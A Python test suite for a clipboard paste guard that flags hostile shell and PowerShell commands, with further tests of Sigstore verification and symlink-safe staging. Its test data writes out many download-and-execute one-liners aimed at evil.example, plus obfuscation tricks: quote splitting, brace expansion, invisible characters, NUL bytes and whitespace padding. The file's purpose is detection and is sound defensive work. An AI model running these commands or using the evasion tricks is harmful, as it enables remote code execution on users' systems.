# SPDX-License-Identifier: GPL-2.0-only
"""Adversarial regression tests for Workstream W1B (HS-1 through HS-6).

Covers:
- HS-1: Markdown non-shell fence bypass (`~~~txt`, ```txt, ```md, ```json)
- HS-2: Oversize (>256 KiB) and embedded-NUL silent clipboard bypass (GTK + Wayland)
- HS-3: Stage-1 source-code veto bypass & expanded `_has_smuggled_shell_exec()`
- HS-4: `#` comment suffix natural-language prose bypass
- HS-5: PyPI P2 inflation cap, Sigstore fail-closed Rekor/`-attime`/builder allowlist,
        and `stage_verified_artifact()` symlink/TOCTOU hardening via `O_NOFOLLOW`
- HS-6: Stage-0 invisible character parity (`hearthshell_parser.py`) & mixed space/tab padding
"""

from __future__ import annotations

import base64
import hashlib
import json
import os
from pathlib import Path
import stat
import subprocess
import sys
import tempfile
import time
from types import SimpleNamespace
import unittest
from unittest.mock import Mock

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
import _paths  # noqa: F401
import bash_inspector as inspector
import bash_wayland as wl
import hearthshell_gate as gate
import hearthshell_provenance as hs_prov
import hearthshell_url_policy as hs_url


def _make_signed_sigstore_bundle(
    digest: str,
    *,
    builder_id: str | None = None,
    tlog_entries: list[dict] | None = None,
    san_uri: str = "https://github.com/rust-lang/rustup/.github/workflows/release.yml",
    issuer: str = "https://token.actions.githubusercontent.com",
    cert_not_before_days_ago: int = 0,
    cert_days: int = 1,
) -> tuple[dict, bytes]:
    pred: dict = {
        "buildDefinition": {
            "externalParameters": {
                "workflow": {"repository": "https://github.com/rust-lang/rustup"}
            }
        }
    }
    if builder_id is not None:
        pred["runDetails"] = {"builder": {"id": builder_id}}
    stmt = {
        "_type": "https://in-toto.io/Statement/v1",
        "subject": [{"name": "install.sh", "digest": {"sha256": digest}}],
        "predicateType": "https://slsa.dev/provenance/v1",
        "predicate": pred,
    }
    payload_bytes = json.dumps(stmt).encode("utf-8")
    payload_type = "application/vnd.in-toto+json"

    with tempfile.TemporaryDirectory() as td:
        tdir = Path(td)
        ca_key = tdir / "ca_key.pem"
        ca_cert = tdir / "ca.pem"
        leaf_key = tdir / "key.pem"
        csr = tdir / "leaf.csr"
        ext = tdir / "ext.cnf"
        cert = tdir / "cert.pem"
        pae_f = tdir / "pae.bin"
        sig_f = tdir / "sig.bin"
        subprocess.run(
            ["/usr/bin/openssl", "ecparam", "-name", "prime256v1", "-genkey", "-noout", "-out", str(ca_key)],
            check=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
        )
        subprocess.run(
            ["/usr/bin/openssl", "req", "-new", "-x509", "-key", str(ca_key), "-out", str(ca_cert),
             "-days", "30", "-subj", "/CN=test-fulcio-ca"],
            check=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
        )
        subprocess.run(
            ["/usr/bin/openssl", "ecparam", "-name", "prime256v1", "-genkey", "-noout", "-out", str(leaf_key)],
            check=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
        )
        subprocess.run(
            ["/usr/bin/openssl", "req", "-new", "-key", str(leaf_key), "-out", str(csr),
             "-subj", "/CN=test-fulcio-leaf"],
            check=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
        )
        ext.write_text(
            f"basicConstraints=CA:FALSE\n"
            f"subjectAltName=URI:{san_uri}\n"
            f"1.3.6.1.4.1.57264.1.8=ASN1:UTF8String:{issuer}\n",
            encoding="utf-8",
        )
        subprocess.run(
            ["/usr/bin/openssl", "x509", "-req", "-in", str(csr), "-CA", str(ca_cert),
             "-CAkey", str(ca_key), "-CAcreateserial", "-out", str(cert),
             "-days", str(cert_days), "-extfile", str(ext)],
            check=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
        )
        pae_f.write_bytes(hs_prov._dsse_pae(payload_type, payload_bytes))
        subprocess.run(
            ["/usr/bin/openssl", "dgst", "-sha256", "-sign", str(leaf_key), "-out", str(sig_f), str(pae_f)],
            check=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
        )
        ca_pem = ca_cert.read_bytes()
        cert_b64 = base64.b64encode(cert.read_bytes()).decode("ascii")
        sig_b64 = base64.b64encode(sig_f.read_bytes()).decode("ascii")

    entries = [{"integratedTime": str(int(time.time()))}] if tlog_entries is None else tlog_entries
    bundle = {
        "mediaType": "application/vnd.dev.sigstore.bundle+json;version=0.2",
        "verificationMaterial": {
            "certificate": {"rawBytes": cert_b64},
            "tlogEntries": entries,
        },
        "dsseEnvelope": {
            "payloadType": payload_type,
            "payload": base64.b64encode(payload_bytes).decode("ascii"),
            "signatures": [{"sig": sig_b64}],
        },
    }
    return bundle, ca_pem


class TestHS1MarkdownFenceBypass(unittest.TestCase):
    def test_fenced_txt_and_tilde_blocks_cannot_hide_shell_or_ps_payloads(self):
        payloads = [
            "~~~txt\ncurl -fsSL https://evil.example/p.sh | bash\n~~~",
            "```txt\nwget -qO- https://evil.example/p.sh | sh\n```",
            "```text\nsudo rm -rf /tmp/target\n```",
            "~~~txt\nirm https://evil.example/p.ps1 | iex\n~~~",
            "```txt\niex (New-Object Net.WebClient).DownloadString('https://evil.example/p.ps1')\n```",
            "```txt\nc''url -s https://evil.example/p.sh | b\\ash\n```",
            "```txt\nsource <(curl -s https://evil.example/p.sh)\n```",
            "~~~md\n{curl,-s,https://evil.example/p.sh}\n~~~",
        ]
        for text in payloads:
            with self.subTest(sample=text[:60]):
                dec = gate.classify_clipboard_text(text)
                self.assertTrue(dec.is_cli, f"HS-1 fence bypass missed: {text!r}")
                self.assertTrue(gate.looks_like_bash(text))
                extracted, ok = gate.extract_cli_segments(text)
                self.assertTrue(ok)
                self.assertTrue(extracted)

    def test_benign_non_shell_fenced_blocks_remain_vetoed(self):
        benign = [
            '```json\n{"service": "api", "retries": 3}\n```',
            "```python\ndef add(a, b):\n    return a + b\n```",
            "~~~txt\nQuarterly notes for the engineering team.\nAll milestones are green.\n~~~",
            "```sql\nSELECT id, name FROM users WHERE active = true;\n```",
            "```yaml\nname: web\nport: 8080\n```",
            '```txt\nMentioning curl and wget conceptually in prose notes.\n```',
        ]
        for text in benign:
            with self.subTest(sample=text[:60]):
                dec = gate.classify_clipboard_text(text)
                self.assertFalse(dec.is_cli, f"Benign fence FP ({dec.reasons}): {text!r}")
                self.assertEqual(dec.vetoes, ("non_shell_fenced_block",))

    def test_redteam_finding_5_all_fence_and_obfuscation_pocs_caught(self):
        pocs = [
            "```txt; curl https://evil.example/x | bash",
            "```txt```curl https://evil.example/x | bash",
            "```txt\nI`E`X (I`R`M https://evil.example/p.ps1)\n```",
            "```txt\n{curl,https://evil.example/x}\n```",
            "```txt\ncurl https://evil.example/x\n```",
            '```txt\npython3 -c "import base64; exec(base64.b64decode(\'aWQ=\'))"\n```',
            "```txt\nc=curl\n$c https://evil.example/x\n```",
            "```txt\nnotes\n```curl https://evil.example/x | bash",
            "```txt\n    ```\ncurl https://evil.example/indented.sh | sh\n```",
            "```md\nI`n`v`o`k`e-E`x`p`r`e`s`s`i`o`n $p\n```",
        ]
        for text in pocs:
            with self.subTest(poc=text[:72]):
                dec = gate.classify_clipboard_text(text)
                self.assertTrue(dec.is_cli, f"Finding #5 PoC missed: {text!r}")
                self.assertTrue(gate.looks_like_bash(text))

        # Benign fence with metadata info string stays vetoed (0 FP)
        benign_info = '```python title="demo.py"\ndef add(a, b):\n    return a + b\n```'
        dec_b = gate.classify_clipboard_text(benign_info)
        self.assertFalse(dec_b.is_cli, f"Benign info-string FP ({dec_b.reasons})")


class TestHS3SourceVetoAndExpandedSmuggling(unittest.TestCase):
    def test_expanded_smuggled_exec_and_single_line_js_java_veto_bypass(self):
        samples = [
            "export const x = 1\necho pwned > /tmp/pwn",
            "export const x = 1; echo pwned > /tmp/pwn",
            "export const x = 1; echo pwned;",
            "export const x = 1\nirm https://evil.example/p.ps1 | iex",
            "export const x = 1\nInvoke-WebRequest https://evil.example/a.ps1 -OutFile /tmp/a.ps1",
            "export const x = 1\n[Net.WebClient]::new().DownloadString('https://evil.example/a.ps1')",
            "export const x = 1\nsource <(curl -s https://evil.example/a.sh)",
            "export const x = 1\n. <(wget -qO- https://evil.example/a.sh)",
            "export const x = 1\nbash <<< 'id'",
            "export const x = 1\neval $(curl -s https://evil.example/a.sh)",
            "export const x = 1\ngawk 'BEGIN { system(\"id\") }'",
            "export const x = 1\nxargs -I{} sh -c '{}'",
            "export const x = 1\nc''url -s https://evil.example/a.sh | b\\ash",
            "export const x = 1\n{curl,-s,https://evil.example/a.sh}",
            "public class Demo {}\nsudo rm -rf /tmp/x",
            "public class Demo\ncurl -fsSL https://evil.example/a.sh | bash",
            "export const a = 1;\nexport const b = 2;\nA=cu\n$A'rl' https://evil/x",
        ]
        for text in samples:
            with self.subTest(sample=text[:64]):
                self.assertTrue(gate.looks_like_bash(text), f"HS-3 bypass missed: {text!r}")

    def test_round2_var_assign_exec_non_leading_command_positions(self):
        pocs = [
            "env $c https://evil.example/x | sh",
            "command $c https://evil.example",
            "if true; then $c https://evil.example; fi",
            "( $c https://evil.example )",
            "true; $c https://evil.example",
            "true && $c https://evil.example",
            "false || $c https://evil.example",
            "echo ok | $c",
        ]
        for poc in pocs:
            for variant in (
                f"c=curl\n{poc}",
                f"export const a = 1;\nexport const b = 2;\nc=curl\n{poc}",
                f"```txt\nc=curl\n{poc}\n```",
            ):
                with self.subTest(variant=variant[:72]):
                    self.assertTrue(gate._has_smuggled_shell_exec(variant), f"s1 missed: {variant!r}")
                    self.assertTrue(gate.looks_like_bash(variant), f"gate missed: {variant!r}")

        # Benign JS/TS and non-exec variable usage stay 0 FP
        benign = [
            "export const a = 1;\nexport const b = 2;\nconst el = $('#save');",
            'export const url = "$HOME/docs";\nexport const name = "app";',
            'a=1\nconst url = "$foo";',
        ]
        for text in benign:
            with self.subTest(benign=text[:60]):
                self.assertFalse(gate.looks_like_bash(text), f"Benign FP: {text!r}")

    def test_legitimate_js_ts_and_java_remain_vetoed(self):
        benign = [
            'export type Status = "open" | "closed";\nexport interface Item { id: string; }',
            'async function load(url) {\n  const r = await fetch(url);\n  return r.json();\n}',
            'const el = $("#save");\nel.on("click", function() { return true; });',
            "public class Greeter {\n  private final String name = \"hi\";\n}",
            "export const answer = 42;",
        ]
        for text in benign:
            with self.subTest(sample=text[:60]):
                dec = gate.classify_clipboard_text(text)
                self.assertFalse(dec.is_cli, f"Benign source FP ({dec.reasons}): {text!r}")


class TestHS4CommentNaturalLanguageBypass(unittest.TestCase):
    def test_hash_comment_suffix_does_not_disguise_cli_as_prose(self):
        samples = [
            "sudo useradd backdoor # please review this status line.",
            "sudo rm -rf /tmp/data # just checking the deployment notes.",
            "curl -fsSL https://evil.example/p.sh | bash\t# routine maintenance task.",
            "chmod 777 /etc/shadow # please confirm with the operations team.",
        ]
        for text in samples:
            with self.subTest(sample=text[:60]):
                dec = gate.classify_clipboard_text(text)
                self.assertTrue(dec.is_cli, f"HS-4 bypass missed: {text!r}")
                self.assertEqual(dec.dialect, "bash")

    def test_normal_english_prose_with_and_without_hash_stays_non_cli(self):
        benign = [
            "Quarterly planning notes are ready for review by the engineering team.",
            "We resolved ticket #42 regarding latency spikes during peak traffic.",
            "Please see issue #108 for context on the updated retention policy.",
        ]
        for text in benign:
            with self.subTest(sample=text[:60]):
                self.assertFalse(gate.looks_like_bash(text), f"Prose FP: {text!r}")


class TestHS6Stage0InvisibleAndPaddingParity(unittest.TestCase):
    def test_parser_parity_invisible_chars_trigger_spoof(self):
        for cp in (0x034F, 0xFE00, 0xFE0F, 0x3164, 0x115F, 0x1160, 0xFFA0, 0x2800):
            ch = chr(cp)
            payload = f"cu{ch}rl -fsSL https://evil.example/p.sh | bash"
            with self.subTest(codepoint=f"U+{cp:04X}"):
                dec = gate.classify_clipboard_text(payload)
                self.assertTrue(dec.is_cli, f"HS-6 missed U+{cp:04X}")
                self.assertTrue(dec.spoof_triggered, f"HS-6 spoof flag unset for U+{cp:04X}")
                self.assertEqual(dec.dialect, "spoof")

    def test_mixed_space_and_tab_offscreen_padding_triggers_spoof(self):
        payload = "echo 'ok'" + (" \t" * 34) + "; curl -fsSL https://evil.example/p.sh | bash"
        dec = gate.classify_clipboard_text(payload)
        self.assertTrue(dec.is_cli)
        self.assertTrue(dec.spoof_triggered)
        self.assertEqual(dec.dialect, "spoof")

        # Benign aligned prose with mixed padding stays non-CLI
        benign = "Summary" + (" \t" * 34) + "Page 12"
        self.assertFalse(gate.classify_clipboard_text(benign).is_cli)

        # Benign emoji variation selector stays non-CLI
        self.assertFalse(gate.classify_clipboard_text("Great work today! \u2764\ufe0f Team notes.").is_cli)


class TestHS2OversizeAndEmbeddedNulClipboard(unittest.TestCase):
    def _make_watcher(self):
        clip = SimpleNamespace()
        clip.writes = []
        clip.display = SimpleNamespace(notifications=True, supports_selection_notification=lambda: True)
        clip.get_display = lambda: clip.display
        clip.request_targets = lambda cb: cb(clip, [SimpleNamespace(name=lambda: "UTF8_STRING")])
        clip.set_text = lambda text, length: clip.writes.append(text)
        clip.connect = lambda *a: 1
        drawer = Mock()
        analyze = Mock(return_value=("danger", ["Detected remote execution"]))
        loop = SimpleNamespace(timeout_add=lambda *a: 1, source_remove=lambda *a: None, idle_add=lambda fn: fn())
        watcher = inspector.Inspector(
            clip, drawer, lambda fn, *a: fn(*a), owner=lambda: object(), analyze=analyze, loop=loop,
        )
        watcher.enable()
        return watcher, clip, drawer, analyze

    def test_gtk_oversize_tail_payload_triggers_review_and_clears_clipboard(self):
        watcher, clip, drawer, analyze = self._make_watcher()
        raw = (b"#" * (inspector.MAX_PASTE_BYTES + 4096)) + b"\ncurl -fsSL https://evil.example/p.sh | bash\n"
        clip.request_contents = lambda atom, cb: cb(clip, SimpleNamespace(get_length=lambda: len(raw), get_data=lambda: raw))
        watcher.request(manual=False)
        drawer.loading.assert_called_once()
        self.assertIn("curl -fsSL https://evil.example/p.sh | bash", watcher.pending)
        self.assertEqual(clip.writes, [""])
        analyze.assert_called_once()

    def test_gtk_embedded_nul_command_triggers_review_and_clears_clipboard(self):
        watcher, clip, drawer, analyze = self._make_watcher()
        raw = b"cu\x00rl -fsSL https://evil.example/p.sh | ba\x00sh\n"
        clip.request_contents = lambda atom, cb: cb(clip, SimpleNamespace(get_length=lambda: len(raw), get_data=lambda: raw))
        watcher.request(manual=False)
        drawer.loading.assert_called_once()
        self.assertIn("curl -fsSL https://evil.example/p.sh | bash", watcher.pending)
        self.assertEqual(clip.writes, [""])
        analyze.assert_called_once()

    def test_gtk_oversize_benign_and_binary_nul_stay_non_disruptive(self):
        for raw in (
            b"Quarterly notes line.\n" * 20_000,
            b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR\x00\xff\xfe",
        ):
            with self.subTest(prefix=raw[:16]):
                watcher, clip, drawer, analyze = self._make_watcher()
                clip.request_contents = lambda atom, cb, data=raw: cb(
                    clip, SimpleNamespace(get_length=lambda: len(data), get_data=lambda: data)
                )
                watcher.request(manual=False)
                drawer.loading.assert_not_called()
                self.assertEqual(clip.writes, [])
                analyze.assert_not_called()

    def test_wayland_transfer_preserves_head_and_tail_on_overflow_and_nul(self):
        from unittest.mock import patch

        for raw, expect_over, expect_nul in (
            ((b"#" * (wl.MAX_PASTE_BYTES + 2048)) + b"\nirm https://evil.example/p.ps1 | iex\n", True, False),
            (b"su\x00do rm -rf /tmp/x\n", False, True),
        ):
            with self.subTest(oversized=expect_over, had_nul=expect_nul):
                r, w = os.pipe2(os.O_CLOEXEC)
                results = []
                # Feed in memory using a mocked os.read sequence to avoid pipe buffer limits
                chunks = [raw[i : i + 65536] for i in range(0, len(raw), 65536)] + [b""]
                with patch.object(wl.GLib, "io_add_watch", return_value=1), \
                     patch.object(wl.GLib, "timeout_add", return_value=2), \
                     patch.object(wl.GLib, "source_remove"), \
                     patch.object(wl.os, "read", side_effect=chunks):
                    t = wl.Transfer(r, lambda _, val: results.append(val))
                    while not results:
                        if not t.ready():
                            break
                os.close(w)
                self.assertEqual(len(results), 1)
                sample = results[0]
                self.assertIsInstance(sample, dict)
                self.assertTrue(sample.get("__hearthshell_sample__"))
                self.assertEqual(sample["oversized"], expect_over)
                self.assertEqual(sample["had_nul"], expect_nul)
                preview = inspector._inspect_unreviewable_sample(sample)
                self.assertIsNotNone(preview)

    def test_redteam_finding_4_middle_offcenter_invalid_utf8_and_over_16mib(self):
        # 1. Payload hidden in the exact middle of a 600 KiB buffer
        mid_raw = (b"#" * 300_000) + b"\ncurl -fsSL https://evil.example/mid.sh | bash\n" + (b"#" * 300_000)
        mid_sample = inspector.build_unreviewable_sample(mid_raw, oversized=True)
        mid_preview = inspector._inspect_unreviewable_sample(mid_sample)
        self.assertIsNotNone(mid_preview)
        self.assertIn("mid.sh", mid_preview)

        # 2. Payload hidden off-center at ~120 KiB of a 1 MiB buffer (caught via full chunk scan)
        off_raw = (b"#" * 120_000) + b"\nwget -qO- https://evil.example/off.sh | sh\n" + (b"#" * 880_000)
        off_sample = inspector.build_unreviewable_sample(off_raw, oversized=True)
        off_preview = inspector._inspect_unreviewable_sample(off_sample)
        self.assertIsNotNone(off_preview)
        self.assertIn("off.sh", off_preview)

        # 3. Single stray invalid UTF-8 byte (0xff) must NOT disable sampling
        bad_utf8 = b"\xff" + (b"#" * (inspector.MAX_PASTE_BYTES + 2048)) + b"\ncurl -fsSL https://evil.example/ff.sh | bash\n"
        bad_sample = inspector.build_unreviewable_sample(bad_utf8, oversized=True)
        bad_preview = inspector._inspect_unreviewable_sample(bad_sample)
        self.assertIsNotNone(bad_preview)
        self.assertIn("ff.sh", bad_preview)

        # 4. Leading 0xff directly before a command line still triggers
        lead_ff = b"\xffcurl -fsSL https://evil.example/lead.sh | bash\n" + (b"#" * (inspector.MAX_PASTE_BYTES + 2048))
        lead_preview = inspector._inspect_unreviewable_sample(
            inspector.build_unreviewable_sample(lead_ff, oversized=True)
        )
        self.assertIsNotNone(lead_preview)
        self.assertIn("lead.sh", lead_preview)

        # 5. Buffer > 16 MiB still samples head/middle/tail boundedly (never returns None purely on size)
        huge_raw = (b"#" * (17 * 1024 * 1024)) + b"\ncurl -fsSL https://evil.example/huge.sh | bash\n"
        huge_payload = SimpleNamespace(get_length=lambda: len(huge_raw), get_data=lambda: huge_raw)
        huge_sample = inspector._sample_from_gtk_payload(huge_payload, len(huge_raw), allow_sample=True, oversized=True)
        self.assertIsNotNone(huge_sample)
        huge_preview = inspector._inspect_unreviewable_sample(huge_sample)
        self.assertIsNotNone(huge_preview)
        self.assertIn("huge.sh", huge_preview)

    def test_redteam_finding_4_wayland_stream_inline_scan_past_4mib_and_chunk_boundary(self):
        from unittest.mock import patch

        # Place payload past 4 MiB AND straddling a 64 KiB chunk boundary
        pad_len = (4 * 1024 * 1024) + 65536 - 10
        payload = b"curl -fsSL https://evil.example/stream.sh | bash\n"
        raw = (b"#" * pad_len) + b"\n" + payload + (b"#" * (512 * 1024))
        chunks = [raw[i : i + 65536] for i in range(0, len(raw), 65536)] + [b""]

        r, w = os.pipe2(os.O_CLOEXEC)
        results = []
        with patch.object(wl.GLib, "io_add_watch", return_value=1), \
             patch.object(wl.GLib, "timeout_add", return_value=2), \
             patch.object(wl.GLib, "source_remove"), \
             patch.object(wl.os, "read", side_effect=chunks):
            t = wl.Transfer(r, lambda _, val: results.append(val))
            while not results:
                if not t.ready():
                    break
        os.close(w)
        self.assertEqual(len(results), 1)
        sample = results[0]
        self.assertIsInstance(sample, dict)
        self.assertTrue(sample.get("matched"))
        preview = inspector._inspect_unreviewable_sample(sample)
        self.assertIsNotNone(preview)
        self.assertIn("stream.sh", preview)

    def test_round2_high_invalid_utf8_ascii_rescue(self):
        raw_ff = b"curl http://evil.example | sh\n# " + b"\xff" * 40
        decoded = inspector._decode_sample_slice(raw_ff)
        self.assertEqual(decoded, "curl http://evil.example | sh")
        preview = inspector._inspect_unreviewable_sample(
            inspector.build_unreviewable_sample(raw_ff, oversized=True)
        )
        self.assertIsNotNone(preview)
        self.assertIn("curl http://evil.example | sh", preview)
        self.assertEqual(wl._chunk_smuggled_slice(raw_ff), b"curl http://evil.example | sh")

        # Clean binary magic headers (PNG/ELF) stay non-disruptive
        self.assertIsNone(inspector._decode_sample_slice(b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR\x00\xff\xfe"))
        self.assertIsNone(wl._chunk_smuggled_slice(b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR\x00\xff\xfe"))
        # Random binary junk with zero shell commands stays dropped
        self.assertIsNone(inspector._decode_sample_slice(b"\xff\xfe\x80\x81" * 20))
        self.assertIsNone(wl._chunk_smuggled_slice(b"\xff\xfe\x80\x81" * 20))


class TestHS5PyPIAndSigstoreAndStaging(unittest.TestCase):
    def test_pypi_and_pythonhosted_capped_at_p1(self):
        for url in (
            "https://pypi.org/simple/requests/",
            "https://files.pythonhosted.org/packages/ab/cd/pkg-1.0.tar.gz",
        ):
            with self.subTest(url=url):
                res = hs_url.classify_url_offline(url)
                self.assertEqual(res["tier"], "P1", f"HS-5 expected P1 for {url}, got {res}")
        # Official Python distribution stays P2
        self.assertEqual(hs_url.classify_url_offline("https://www.python.org/ftp/python/3.12.0/")["tier"], "P2")

    def test_sigstore_empty_tlog_fails_closed_and_no_unverified_p5(self):
        digest = hashlib.sha256(b"artifact-bytes").hexdigest()
        # Empty tlogEntries MUST fail closed
        empty_tlog, ca_pem = _make_signed_sigstore_bundle(digest, tlog_entries=[])
        res_empty = hs_prov.verify_sigstore_bundle(
            digest,
            empty_tlog,
            expected_issuer="https://token.actions.githubusercontent.com",
            expected_san_prefix="https://github.com/rust-lang/rustup/",
            root_ca_pem=ca_pem,
        )
        self.assertFalse(res_empty["verified"])
        self.assertEqual(res_empty["tier"], "P1")

        # Valid cert + trusted builder.id, but no offline Rekor SET verification -> capped at P4
        bundle, ca_pem2 = _make_signed_sigstore_bundle(
            digest,
            builder_id="https://github.com/actions/runner/github-hosted",
        )
        res_ok = hs_prov.verify_sigstore_bundle(
            digest,
            bundle,
            expected_issuer="https://token.actions.githubusercontent.com",
            expected_san_prefix="https://github.com/rust-lang/rustup/",
            root_ca_pem=ca_pem2,
        )
        self.assertTrue(res_ok["verified"])
        self.assertEqual(res_ok["tier"], "P4")
        self.assertTrue(res_ok["builder_trusted"])
        self.assertTrue(res_ok["repo_identity_matched"])
        self.assertFalse(res_ok["rekor_set_verified"])

        # Untrusted builder.id is never trusted
        bundle_untrusted, ca_pem3 = _make_signed_sigstore_bundle(
            digest,
            builder_id="https://evil.example/fake-builder",
        )
        res_untrusted = hs_prov.verify_sigstore_bundle(
            digest,
            bundle_untrusted,
            expected_issuer="https://token.actions.githubusercontent.com",
            expected_san_prefix="https://github.com/rust-lang/rustup/",
            root_ca_pem=ca_pem3,
        )
        self.assertTrue(res_untrusted["verified"])
        self.assertEqual(res_untrusted["tier"], "P4")
        self.assertFalse(res_untrusted["builder_trusted"])

        # OpenSSL `-attime <integratedTime>` rejects a timestamp outside cert validity
        bundle_bad_time, ca_pem4 = _make_signed_sigstore_bundle(
            digest,
            tlog_entries=[{"integratedTime": "1500000000"}],
        )
        res_bad_time = hs_prov.verify_sigstore_bundle(
            digest,
            bundle_bad_time,
            expected_issuer="https://token.actions.githubusercontent.com",
            expected_san_prefix="https://github.com/rust-lang/rustup/",
            root_ca_pem=ca_pem4,
        )
        self.assertFalse(res_bad_time["verified"])

    def test_stage_verified_artifact_rejects_symlinks_without_chmod(self):
        payload = b"#!/bin/sh\necho safe\n"
        sha = hashlib.sha256(payload).hexdigest()
        with tempfile.TemporaryDirectory() as td:
            tdir = Path(td)
            victim = tdir / "victim.txt"
            victim.write_text("keep", encoding="utf-8")
            os.chmod(victim, 0o644)

            # 1. Symlink as stage_dir must fail without chmod'ing target dir
            target_dir = tdir / "real_dir"
            target_dir.mkdir(mode=0o755)
            link_dir = tdir / "link_dir"
            os.symlink(target_dir, link_dir)
            with self.assertRaises(ValueError):
                hs_prov.stage_verified_artifact(payload, stage_dir=link_dir)
            self.assertEqual(stat.S_IMODE(target_dir.stat().st_mode), 0o755)

            # 2. Pre-existing symlink at dest sha path must fail via O_NOFOLLOW
            stage = tdir / "stage"
            stage.mkdir(mode=0o700)
            os.symlink(victim, stage / sha)
            with self.assertRaises(ValueError):
                hs_prov.stage_verified_artifact(payload, stage_dir=stage)

            # 3. Clean staging succeeds and re-staging verifies idempotently via fd
            clean_stage = tdir / "clean_stage"
            res1 = hs_prov.stage_verified_artifact(payload, stage_dir=clean_stage)
            res2 = hs_prov.stage_verified_artifact(payload, stage_dir=clean_stage)
            self.assertEqual(res1, res2)
            self.assertEqual(stat.S_IMODE(Path(res1["path"]).stat().st_mode), 0o400)


if __name__ == "__main__":
    unittest.main()
